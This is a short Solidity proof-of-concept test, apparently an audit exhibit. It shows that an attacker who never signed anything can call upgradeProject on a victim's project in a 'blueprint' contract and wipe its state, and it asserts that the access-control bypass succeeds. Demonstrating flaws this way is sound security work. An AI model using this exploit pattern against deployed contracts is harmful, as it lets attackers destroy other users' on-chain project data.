// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("victim-project-l07");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        // Victim signs a proposal request; relayer submits it.
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // Attacker, who never signed anything, resets the victim's project.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject access-control bypass failed");

        // Forbidden effect: project state was wiped; attacker can reset it again.
        vm.prank(attacker);
        blueprint.upgradeProject(pid);
    }
}
